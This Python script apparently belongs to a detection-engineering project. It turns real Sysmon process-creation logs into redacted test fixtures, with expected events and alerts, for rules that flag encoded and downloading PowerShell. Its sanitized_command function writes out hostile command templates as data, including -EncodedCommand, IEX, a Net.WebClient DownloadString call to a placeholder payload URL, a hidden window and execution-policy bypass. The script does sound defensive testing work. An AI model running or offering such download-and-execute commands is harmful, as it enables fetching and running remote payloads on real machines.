#!/usr/bin/env python3
"""Build a small, consistently redacted fixture from selected real Event ID 1 structures."""

import argparse
import copy
import json
import sys
import xml.etree.ElementTree as ET
from pathlib import Path, PureWindowsPath
from uuid import NAMESPACE_URL, uuid5


PROJECT_ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PROJECT_ROOT))

from src.detection_engine import DetectionEngine, build_alert  # noqa: E402
from src.feature_extractor import (  # noqa: E402
    DOWNLOAD_INDICATORS,
    ENCODED_INDICATORS,
    extract_features,
)
from src.sysmon_parser import (  # noqa: E402
    _child,
    _local_name,
    element_to_candidate_event,
    iter_candidate_events,
    iter_event_xml,
)


ET.register_namespace("", "http://schemas.microsoft.com/win/2004/08/events/event")


TARGET_COUNTS = {
    "both_rules": 1,
    "encoded_only": 2,
    "download_only": 2,
    "unmatched_powershell": 2,
    "unmatched_non_powershell": 2,
    "remote_management_host": 1,
}


def process_name(value):
    return PureWindowsPath(str(value or "").replace("/", "\\")).name.lower()


def classify(event):
    encoded = bool(set(event.matched_indicators).intersection(ENCODED_INDICATORS))
    download = bool(set(event.matched_indicators).intersection(DOWNLOAD_INDICATORS))
    if event.is_powershell and encoded and download:
        return "both_rules"
    if event.is_powershell and encoded:
        return "encoded_only"
    if event.is_powershell and download:
        return "download_only"
    if event.is_powershell and not encoded and not download:
        return "unmatched_powershell"
    if event.is_remote_management_host and not encoded and not download:
        return "remote_management_host"
    if not event.is_powershell and not encoded and not download:
        return "unmatched_non_powershell"
    return None


def sanitized_command(image_name, indicators):
    indicators = set(indicators)
    parts = [image_name or "process.exe"]
    if "encoded_command" in indicators:
        parts.extend(["-EncodedCommand", "[REDACTED_BASE64]"])
    elif "encoded_command_short" in indicators:
        parts.extend(["-enc", "[REDACTED_BASE64]"])
    if "from_base64_string" in indicators:
        parts.append("[Convert]::FromBase64String('[REDACTED_BASE64]')")
    if "invoke_expression" in indicators or "iex" in indicators:
        parts.append("IEX")
    if "download_string" in indicators:
        parts.append("(New-Object Net.WebClient).DownloadString('https://redacted.invalid/payload')")
    if "download_file" in indicators:
        parts.append("(New-Object Net.WebClient).DownloadFile('https://redacted.invalid/file','C:\\Fixture\\file')")
    if "invoke_web_request" in indicators:
        parts.append("Invoke-WebRequest https://redacted.invalid/resource")
    if "iwr" in indicators:
        parts.append("iwr https://redacted.invalid/resource")
    if "web_client" in indicators and not ({"download_string", "download_file"} & indicators):
        parts.append("New-Object Net.WebClient")
    if "hidden_window" in indicators:
        parts.extend(["-WindowStyle", "Hidden"])
    if "execution_policy_bypass" in indicators:
        parts.extend(["-ExecutionPolicy", "Bypass"])
    if "no_profile" in indicators:
        parts.append("-NoProfile")
    if len(parts) == 1:
        parts.extend(["-Command", "[REDACTED]"])
    return " ".join(parts)


def data_items(element):
    event_data = _child(element, "EventData")
    return [] if event_data is None else [item for item in event_data if _local_name(item.tag) == "Data"]


def sanitize_element(original, source_index, fixture_index, indicators, remove_optional=False):
    element = copy.deepcopy(original)
    system = _child(element, "System")
    computer = _child(system, "Computer")
    if computer is not None:
        computer.text = "fixture-host"
    record_id = _child(system, "EventRecordID")
    if record_id is not None:
        record_id.text = str(900000 + fixture_index)
    security = _child(system, "Security")
    if security is not None:
        security.attrib["UserID"] = "S-1-5-18"
    execution = _child(system, "Execution")
    if execution is not None:
        execution.attrib["ProcessID"] = "500"
        execution.attrib["ThreadID"] = "501"

    optional_to_remove = {
        "CurrentDirectory", "IntegrityLevel", "Hashes", "ParentProcessGuid",
        "ParentProcessId", "ParentImage", "ParentCommandLine",
    }
    event_data = _child(element, "EventData")
    image_name = None
    parent_name = None
    for item in list(data_items(element)):
        name = item.attrib.get("Name")
        if remove_optional and name in optional_to_remove:
            event_data.remove(item)
            continue
        if name == "User":
            item.text = "LAB\\fixture_user"
        elif "Guid" in name or "GUID" in name:
            value = uuid5(NAMESPACE_URL, "fixture|%s|%s|%s" % (source_index, fixture_index, name))
            item.text = "{%s}" % str(value).upper()
        elif name == "ProcessId":
            item.text = str(1000 + fixture_index)
        elif name == "ParentProcessId":
            item.text = str(800 + fixture_index)
        elif name == "Image":
            image_name = process_name(item.text)
            item.text = "C:\\Fixture\\%s" % image_name
        elif name == "ParentImage":
            parent_name = process_name(item.text)
            item.text = "C:\\Fixture\\%s" % parent_name
        elif name == "CurrentDirectory":
            item.text = "C:\\Fixture\\"
        elif name == "Hashes":
            item.text = "MD5=%s,SHA256=%s" % ("0" * 32, "0" * 64)
    for item in data_items(element):
        name = item.attrib.get("Name")
        if name == "CommandLine":
            item.text = sanitized_command(image_name, indicators)
        elif name == "ParentCommandLine":
            item.text = "%s [REDACTED]" % (parent_name or "parent.exe")
    return element


def select_real_samples(input_path):
    selected = []
    counts = {name: 0 for name in TARGET_COUNTS}
    for record_index, xml_text, error in iter_event_xml(input_path):
        if error:
            continue
        element = ET.fromstring(xml_text)
        event_id, event = element_to_candidate_event(element, input_path, record_index)
        if event_id != 1 or event is None:
            continue
        derived = extract_features(event)
        category = classify(derived)
        if category and counts[category] < TARGET_COUNTS[category]:
            selected.append({"source_record_index": record_index, "category": category, "element": element, "indicators": derived.matched_indicators})
            counts[category] += 1
        if all(counts[name] >= target for name, target in TARGET_COUNTS.items()):
            break
    missing = {name: TARGET_COUNTS[name] - counts[name] for name in TARGET_COUNTS if counts[name] < TARGET_COUNTS[name]}
    if missing:
        raise RuntimeError("real log does not contain required fixture categories: %s" % missing)
    return selected


def write_fixture(input_path, fixture_dir):
    fixture_dir = Path(fixture_dir)
    fixture_dir.mkdir(parents=True, exist_ok=True)
    selected = select_real_samples(input_path)
    boundary_source = next(item for item in selected if item["category"] == "unmatched_powershell")
    selected.append({**boundary_source, "category": "optional_fields_removed_boundary", "synthetic_boundary": True})

    fixture_path = fixture_dir / "sysmon_event_id_1_samples.xml"
    fixture_metadata = []
    xml_blocks = []
    for fixture_index, item in enumerate(selected, 1):
        sanitized = sanitize_element(
            item["element"], item["source_record_index"], fixture_index,
            item["indicators"], remove_optional=item.get("synthetic_boundary", False),
        )
        ET.indent(sanitized, space="  ")
        xml_blocks.append(ET.tostring(sanitized, encoding="unicode"))
        fixture_metadata.append({
            "fixture_record_index": fixture_index,
            "source_record_index": item["source_record_index"],
            "category": item["category"],
            "derived_from_real_log": True,
            "synthetic_optional_field_removal": bool(item.get("synthetic_boundary", False)),
        })
    fixture_path.write_text("\n".join(xml_blocks) + "\n", encoding="utf-8")

    engine = DetectionEngine(PROJECT_ROOT / "config" / "selected_detection_rules.yml")
    expected_events = []
    expected_alerts = []
    for metadata, item in zip(fixture_metadata, iter_candidate_events(fixture_path)):
        if item.error or item.event is None:
            raise RuntimeError("generated fixture does not parse: %s" % item.error)
        event = extract_features(item.event)
        event_json = json.loads(event.json())
        expected_events.append({**metadata, "event": event_json})
        matches = engine.evaluate(event)
        alert = build_alert(event, matches)
        if alert is not None:
            expected_alerts.append({
                "fixture_record_index": item.original_record_index,
                "category": metadata["category"],
                "alert": json.loads(alert.json()),
            })
    (fixture_dir / "expected_events.json").write_text(json.dumps(expected_events, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    (fixture_dir / "expected_alerts.json").write_text(json.dumps(expected_alerts, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    category_counts = {}
    for item in fixture_metadata:
        category_counts[item["category"]] = category_counts.get(item["category"], 0) + 1
    return {"fixture_records": len(expected_events), "expected_alerts": len(expected_alerts), "categories": category_counts}


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--input", type=Path, required=True)
    parser.add_argument("--fixture-dir", type=Path, default=PROJECT_ROOT / "tests" / "fixtures")
    args = parser.parse_args()
    print(json.dumps(write_fixture(args.input, args.fixture_dir), ensure_ascii=False))


if __name__ == "__main__":
    main()
